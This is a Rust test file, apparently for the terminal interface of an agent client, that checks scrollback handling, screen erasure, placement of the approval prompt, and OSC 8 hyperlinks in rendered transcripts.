    app.begin_approval(approval_request("ls"), tx);
    let mut panel = crate::agents_panel::AgentsPanel::new();
    panel.set_rows((1..=6).map(panel_row).collect());
    app.agents = Some(panel);
    screen.render(&mut app).unwrap();
    assert!(app.committed_under_overlay);
    app.handle_input(crate::Input::Key(KeyEvent::new(
        KeyCode::Esc,
        KeyModifiers::NONE,
    )));
    screen.render(&mut app).unwrap();
    assert!(app.approval.is_some());
    assert_each_note_once(&screen);
}

#[test]
fn closing_the_ticket_dialog_over_a_pending_approval_leaves_the_last_message_on_screen() {
    let mut screen = screen(40, 14);
    let mut app = app();
    tall_transcript(&mut screen, &mut app);
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(approval_request("ls"), tx);
    app.dialogs.begin(Dialog::Ticket(ticket()));
    screen.render(&mut app).unwrap();
    assert!(app.committed_under_overlay);
    app.dialogs.close(DialogKind::Ticket);
    screen.render(&mut app).unwrap();
    assert!(app.approval.is_some());
    assert_each_note_once(&screen);
}

fn contains_in_order(haystack: &[u8], needles: &[&[u8]]) -> bool {
    let mut from = 0;
    for needle in needles {
        match haystack[from..]
            .windows(needle.len())
            .position(|window| window == *needle)
        {
            Some(at) => from += at + needle.len(),
            None => return false,
        }
    }
    true
}

#[test]
fn viewing_an_agent_erases_the_scrollback_and_writes_only_that_transcript() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    for i in 0..20 {
        if i % 4 == 0 {
            app.transcript.user(format!("question {i}"));
        }
        app.transcript.notice(format!("main {i}"));
        harness.render(&mut app, "filling");
    }
    assert!(harness.scrollback().iter().any(|r| r.contains("main 0")));
    app.view_of("agent-1".into())
        .transcript
        .user("the agent's task".into());
    for i in 0..20 {
        app.view_of("agent-1".into())
            .transcript
            .notice(format!("agent {i}"));
    }
    app.view(Some("agent-1".into()));
    let writes = harness.writes_of(&mut app).concat();
    assert!(
        contains_in_order(&writes, &[b"\x1b[2J", b"\x1b[3J"]),
        "the screen is erased, then the scrollback: {:?}",
        String::from_utf8_lossy(&writes)
    );
    harness.render(&mut app, "after viewing an agent");
    let mut seen = harness.scrollback();
    seen.extend(harness.real());
    assert!(
        seen.iter().any(|r| r.contains("> the agent's task")),
        "{seen:?}"
    );
    assert!(seen.iter().any(|r| r.contains("agent 19")), "{seen:?}");
    assert!(!seen.iter().any(|r| r.contains("main ")), "{seen:?}");
    let task = seen
        .iter()
        .filter(|r| r.contains("the agent's task"))
        .count();
    assert_eq!(task, 1, "{seen:?}");

    // The main conversation moved on while hidden, and comes back whole.
    app.transcript.notice("arrived while hidden");
    app.view(None);
    let writes = harness.writes_of(&mut app).concat();
    assert!(contains_in_order(&writes, &[b"\x1b[2J", b"\x1b[3J"]));
    harness.render(&mut app, "back on main");
    let mut seen = harness.scrollback();
    seen.extend(harness.real());
    for i in 0..20 {
        let text = format!("· main {i}");
        let count = seen.iter().filter(|r| r.trim_end() == text).count();
        assert_eq!(count, 1, "{text}: {seen:?}");
    }
    let questions: Vec<&str> = seen
        .iter()
        .map(|r| r.trim_end())
        .filter(|r| r.starts_with("> question"))
        .collect();
    assert_eq!(
        questions,
        [
            "> question 0",
            "> question 4",
            "> question 8",
            "> question 12",
            "> question 16"
        ],
        "{seen:?}"
    );
    assert!(seen.iter().any(|r| r.contains("arrived while hidden")));
    assert!(!seen.iter().any(|r| r.contains("agent ")), "{seen:?}");
}

#[test]
fn a_user_message_committed_at_the_top_of_the_screen_keeps_its_row_and_blank() {
    let mut harness = emulated::Harness::new(30, 8);
    let mut app = app();
    for i in 0..14 {
        app.transcript.notice(format!("n{i}"));
        harness.render(&mut app, "filling");
    }
    app.transcript.user("hello there".into());
    harness.render(&mut app, "user");
    for i in 0..6 {
        app.transcript.notice(format!("after {i}"));
        harness.render(&mut app, "after");
    }
    let seen = harness.scrollback();
    let at = seen
        .iter()
        .position(|r| r == "> hello there")
        .unwrap_or_else(|| panic!("{seen:?}"));
    assert_eq!(seen[at + 1], "", "{seen:?}");
    assert_eq!(seen[at + 2], "· after 0", "{seen:?}");
    assert_eq!(seen.iter().filter(|r| r.contains("hello there")).count(), 1);
}

#[test]
fn settled_rows_leave_the_screen_by_line_feeds_at_the_bottom_of_top_margins() {
    fn scrolled(region: std::ops::Range<u16>, count: u16) -> (Vec<String>, Vec<String>) {
        let mut harness = emulated::Harness::new(10, 6);
        for row in 0..6 {
            harness.paint(row, &format!("r{row}"));
        }
        let backend = harness.screen.terminal.backend_mut();
        Anchor::begin_frame(backend);
        backend.scroll_region_up(region, count).unwrap();
        Anchor::end_frame(backend).unwrap();
        (harness.scrollback(), harness.real())
    }

    // Rows above a viewport that sits below the top: the rest of the screen stays put.
    let (history, screen) = scrolled(0..3, 2);
    assert_eq!(history, ["r0", "r1"]);
    assert_eq!(screen, ["r2", "", "", "r3", "r4", "r5"]);

    // A one-row region cannot be margins, so the whole screen scrolls.
    let (history, screen) = scrolled(0..1, 1);
    assert_eq!(history, ["r0"]);
    assert_eq!(screen, ["r1", "r2", "r3", "r4", "r5", ""]);
}

#[test]
fn scrolls_up_spots_su_and_nothing_else() {
    assert!(emulated::scrolls_up(b"x\x1b[1;1r\x1b[1S\x1b[r"));
    assert!(emulated::scrolls_up(b"\x1b[S"));
    assert!(!emulated::scrolls_up(
        b"\x1b[1;5r\x1b[5;1H\n\x1b[r\x1b[2J\x1b[1T"
    ));
}

#[test]
fn clearing_with_a_reprint_leaves_only_the_new_conversation() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    for i in 0..20 {
        app.transcript.notice(format!("old {i}"));
        harness.render(&mut app, "filling");
    }
    assert!(harness.scrollback().iter().any(|r| r.contains("old 0")));
    app.transcript.clear();
    app.transcript.notice("cleared");
    app.reprint = true;
    harness.render(&mut app, "after clear");
    let mut seen = harness.scrollback();
    seen.extend(harness.real());
    assert!(!seen.iter().any(|r| r.contains("old ")), "{seen:?}");
    assert!(seen.iter().any(|r| r.contains("cleared")), "{seen:?}");
}

#[test]
fn clear_live_keeps_scrollback_and_blanks_the_rows_below_the_transcript() {
    let mut screen = screen(30, 10);
    let mut app = app();
    for i in 0..12 {
        app.transcript.notice(format!("n{i}"));
    }
    screen.render(&mut app).unwrap();
    screen.commit_all(&mut app).unwrap();
    let before = rows(screen.backend().scrollback());
    let exit_top = usize::from(screen.exit_top().row());
    screen.clear_live().unwrap();
    assert_eq!(rows(screen.backend().scrollback()), before);
    let visible = rows(screen.backend().buffer());
    assert!(
        visible[exit_top..].iter().all(|r| r.trim().is_empty()),
        "{visible:?}"
    );
    let expected: Vec<String> = (0..12).map(|i| format!("· n{i}")).collect();
    assert_eq!(nonblank(everything(&screen)), expected);
    assert_eq!(
        screen.backend().cursor_position(),
        Position::new(0, 9),
        "the cursor is parked on the terminal's last row"
    );
}

#[test]
fn leaving_without_committing_loses_nothing_that_was_committed() {
    let mut screen = screen(30, 10);
    let mut app = app();
    for i in 0..3 {
        app.transcript.notice(format!("n{i}"));
    }
    screen.render(&mut app).unwrap();
    screen.commit_all(&mut app).unwrap();
    screen.clear_live().unwrap();
    let expected: Vec<String> = (0..3).map(|i| format!("· n{i}")).collect();
    assert_eq!(nonblank(everything(&screen)), expected);
    assert_eq!(
        screen.backend().cursor_position(),
        Position::new(0, 9),
        "the cursor is parked on the terminal's last row"
    );
}

/// A parser driven by what `erase_rows_to` writes, with `row N` on every row.
fn filled(width: u16, height: u16) -> vt100::Parser {
    let nz = |n: u16| std::num::NonZeroU16::new(n).expect("a terminal has rows and columns");
    let mut parser = vt100::Parser::new(nz(height), nz(width), 0);
    let mut fill = String::new();
    for row in 0..height {
        fill.push_str(&format!("\x1b[{};1Hrow{row}", row + 1));
    }
    parser.process(fill.as_bytes());
    parser
}

fn parsed_rows(parser: &vt100::Parser, width: u16) -> Vec<String> {
    parser
        .screen()
        .rows(0, width)
        .map(|r| r.trim_end().to_string())
        .collect()
}

#[test]
fn erase_rows_to_blanks_the_rows_from_top_down_and_parks_the_cursor_on_the_last() {
    let (width, height) = (10, 8);
    let mut parser = filled(width, height);
    let mut bytes: Vec<u8> = Vec::new();
    erase_rows_to(&mut bytes, 3, height).unwrap();
    parser.process(&bytes);
    assert_eq!(
        parsed_rows(&parser, width),
        ["row0", "row1", "row2", "", "", "", "", ""]
    );
    assert_eq!(parser.screen().cursor_position(), (height - 1, 0));
    assert!(
        !bytes.windows(4).any(|w| w == b"\x1b[2J") && !bytes.windows(3).any(|w| w == b"\x1b[J"),
        "no whole-screen erase: {:?}",
        String::from_utf8_lossy(&bytes)
    );
}

#[test]
fn erase_rows_to_with_nothing_to_erase_only_parks_the_cursor() {
    let mut bytes: Vec<u8> = Vec::new();
    erase_rows_to(&mut bytes, 8, 8).unwrap();
    assert_eq!(
        String::from_utf8(bytes).unwrap(),
        "\x1b[8;1H",
        "no row is erased"
    );
}

#[test]
fn clear_live_blanks_nothing_when_the_published_row_is_at_the_terminal_height() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    app.transcript.user("asked".into());
    harness.render(&mut app, "a message above the box");
    assert_eq!(harness.screen.exit_top().row(), 8);
    harness.resize(40, 8);
    let before = harness.real();
    harness.screen.clear_live().unwrap();
    assert_eq!(harness.real(), before, "no row is blanked");
    assert_eq!(harness.cursor(), Position::new(0, 7));
}

#[test]
fn clear_live_erases_the_rows_below_the_transcript_and_parks_the_cursor_on_the_last() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    for i in 0..10 {
        app.transcript.user(format!("q{i}"));
        harness.render(&mut app, "filling");
    }
    harness.screen.commit_all(&mut app).unwrap();
    let top = usize::from(harness.screen.exit_top().row());
    let above: Vec<String> = harness.real()[..top].to_vec();
    assert!(above.iter().any(|r| !r.is_empty()), "{above:?}");
    let history = harness.scrollback();

    harness.screen.clear_live().unwrap();
    assert_eq!(harness.scrollback(), history, "the scrollback is untouched");
    let real = harness.real();
    assert_eq!(real[..top], above[..], "the transcript rows stay");
    assert!(
        real[top..].iter().all(|r| r.is_empty()),
        "the rows below the transcript are blank: {real:?}"
    );
    assert_eq!(harness.cursor(), Position::new(0, 11));
}

#[test]
fn clear_for_child_blanks_the_live_area_and_leaves_the_cursor_at_its_top() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    for i in 0..14 {
        app.transcript.notice(format!("n{i}"));
        harness.render(&mut app, "filling");
    }
    // `/clear` releases the retired entries, so the live area sits below committed transcript
    // rows instead of filling the screen.
    app.transcript.clear();
    app.transcript.notice("fresh");
    harness.render(&mut app, "after clear");
    let top = harness.screen.area().top();
    assert!(top > 0, "the live area sits below transcript rows");
    let above: Vec<String> = harness.real()[..usize::from(top)].to_vec();
    assert!(above.iter().any(|r| !r.is_empty()), "{above:?}");
    let history = harness.scrollback();

    harness.screen.clear_for_child().unwrap();
    assert_eq!(
        harness.scrollback(),
        history,
        "nothing scrolls into history"
    );
    let real = harness.real();
    assert_eq!(
        real[..usize::from(top)],
        above[..],
        "the transcript rows stay"
    );
    assert!(
        real[usize::from(top)..].iter().all(|r| r.is_empty()),
        "the live area is blank: {real:?}"
    );
    assert_eq!(harness.cursor(), Position::new(0, top));
}

/// Where the approval prompt's top border is on the emulator's screen.
fn approval_top(harness: &emulated::Harness) -> usize {
    let real = harness.real();
    real.iter()
        .position(|r| r.starts_with('\u{250c}') && r.contains(" approval "))
        .unwrap_or_else(|| panic!("no approval prompt on screen: {real:?}"))
}

#[test]
fn the_exit_row_is_published_after_every_frame() {
    let mut harness = emulated::Harness::new(40, 12);
    let mut app = app();
    app.transcript.user("asked".into());
    harness.render(&mut app, "the box alone");
    assert_eq!(harness.screen.exit_top().row(), 12 - 4, "the box's top row");

    app.session.queued = vec!["waiting".into()];
    harness.render(&mut app, "a queued message");
    assert_eq!(
        harness.screen.exit_top().row(),
        12 - 4 - 2,
        "the queued message and its hint"
    );
    app.session.queued.clear();

    app.transcript.notice("held above the prompt");
    let (tx, _rx) = oneshot::channel();
    app.begin_approval(approval_request("ls"), tx);
    harness.render(&mut app, "an approval");
    let top = approval_top(&harness);
    assert_eq!(usize::from(harness.screen.exit_top().row()), top);

    harness.screen.commit_all(&mut app).unwrap();
    assert_eq!(
        usize::from(harness.screen.exit_top().row()),
        top,
        "after the final commit the prompt is still the first row below the transcript"
    );
    app.approval = None;

    let handle = harness.screen.exit_top();
    harness.render(&mut app, "back to the box");
    assert_eq!(harness.screen.exit_top().row(), 12 - 4);
    let seen = std::thread::spawn(move || handle.row()).join().unwrap();
    assert_eq!(seen, 12 - 4, "a clone sees the published row");
}

/// Where the welcome block's nib starts on a test backend's screen, or `None` when the block is
/// not drawn.
fn welcome_top(screen: &mut Screen<TestBackend>) -> Option<usize> {
    rows(screen.backend().buffer())
        .iter()
        .position(|r| r.trim_end() == "  ╭─────────────╮")
}

#[test]
fn the_exit_row_starts_at_the_welcome_block_a_fresh_conversation_shows() {
    let mut screen = screen(80, 26);
    let mut app = app();
    screen.render(&mut app).unwrap();
    let nib = welcome_top(&mut screen).expect("the welcome is drawn");
    assert_eq!(usize::from(screen.exit_top().row()), nib);

    app.transcript.user("hello".into());
    screen.render(&mut app).unwrap();
    assert_eq!(welcome_top(&mut screen), None, "the welcome is gone");
    assert_eq!(
        usize::from(screen.exit_top().row()),
        26 - 4,
        "the box's top row once the welcome is gone"
    );
}

#[test]
fn clear_live_erases_the_welcome_block_a_fresh_conversation_shows() {
    let mut harness = emulated::Harness::new(80, 26);
    let mut app = app();
    harness.render(&mut app, "a fresh conversation");
    harness.screen.commit_all(&mut app).unwrap();
    let top = usize::from(harness.screen.exit_top().row());
    let before = harness.real();
    assert!(
        before[top..].iter().any(|r| r.contains("fontaine")),
        "the welcome is inside the erased rows: {before:?}"
    );

    harness.screen.clear_live().unwrap();
    let real = harness.real();
    assert!(
        real[top..].iter().all(|r| r.is_empty()),
        "the welcome and the box are gone: {real:?}"
    );
    assert_eq!(harness.cursor(), Position::new(0, 25));
}

/// The `(id, target)` of every OSC 8 open sequence in `text`.
fn osc_links(text: &str) -> Vec<(String, String)> {
    text.split("\x1b]8;")
        .skip(1)
        .filter_map(|part| {
            let params = part.split_once("\x1b\\")?.0;
            let (id, target) = params.split_once(';')?;
            (!target.is_empty()).then(|| (id.to_string(), target.to_string()))
        })
        .collect()
}

/// `text` without its OSC 8 open and close sequences.
fn strip_osc(text: &str) -> String {
    let mut out = String::new();
    let mut rest = text;
    while let Some(at) = rest.find("\x1b]8;") {
        out.push_str(&rest[..at]);
        let end = rest[at..].find("\x1b\\").expect("an OSC 8 sequence ends");
        rest = &rest[at + end + 2..];
    }
    out.push_str(rest);
    out
}

fn settled(width: u16, enabled: bool, dir: &std::path::Path, reply: &str) -> Vec<String> {
    let mut screen = screen(width, 20);
    let mut app = app();
    app.links.enabled = enabled;
    app.links.configure(dir, Some(("o".into(), "r".into())));
    app.on_event(SessionEvent::Assistant(reply.into()));
    screen.commit_all(&mut app).unwrap();
    everything(&screen)
}

#[test]
fn settled_links_reach_scrollback_with_their_targets() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join("sub")).unwrap();
    std::fs::write(dir.path().join("sub/a.txt"), "x").unwrap();
    let reply = "see https://a.io/x and #83 and sub/a.txt:2 and sub/none.txt:2\n";
    let all = settled(100, true, dir.path(), reply).join("\n");
    let targets: Vec<String> = osc_links(&all).into_iter().map(|(_, t)| t).collect();
    assert!(
        targets.contains(&"https://a.io/x".to_string()),
        "{targets:?}"
    );
    assert!(
        targets.contains(&"https://github.com/o/r/issues/83".to_string()),
        "{targets:?}"
    );
    assert!(
        targets
            .iter()
            .any(|t| t.starts_with("file://") && t.ends_with("/sub/a.txt")),
        "{targets:?}"
    );
    assert!(
        !targets.iter().any(|t| t.contains("none.txt")),
        "{targets:?}"
    );
    assert!(strip_osc(&all).contains("see https://a.io/x and #83 and sub/a.txt:2"));
}

#[test]
fn an_issue_number_without_a_remote_is_plain_text() {
    let mut screen = screen(60, 20);
    let mut app = app();
    app.links.enabled = true;
    app.links
        .configure(std::path::Path::new("/nonexistent-dir"), None);
    app.on_event(SessionEvent::Assistant("fixes #83 now\n".into()));
    screen.commit_all(&mut app).unwrap();
    let all = everything(&screen).join("\n");
    assert!(osc_links(&all).is_empty(), "{all:?}");
    assert!(all.contains("fixes #83 now"));
}

#[test]
fn links_do_not_change_how_a_transcript_wraps() {
    let dir = tempfile::tempdir().unwrap();
    let reply = "intro text https://example.com/a/very/long/path/that/must/split and #83 end\n";
    let on = settled(24, true, dir.path(), reply);
    let off = settled(24, false, dir.path(), reply);
    assert_eq!(on.len(), off.len());
    let on_plain: Vec<String> = on.iter().map(|r| strip_osc(r)).collect();
    assert_eq!(on_plain, off);
    assert!(osc_links(&off.join("\n")).is_empty());
    let url_rows: Vec<Vec<(String, String)>> = on
        .iter()
        .map(|r| osc_links(r))
        .filter(|l| l.iter().any(|(_, t)| t.starts_with("https://example.com")))
        .collect();
    assert!(url_rows.len() >= 2, "{on:?}");
    let ids: Vec<&String> = url_rows.iter().map(|l| &l[0].0).collect();
    assert!(ids.iter().all(|id| **id == *ids[0]), "{ids:?}");
}
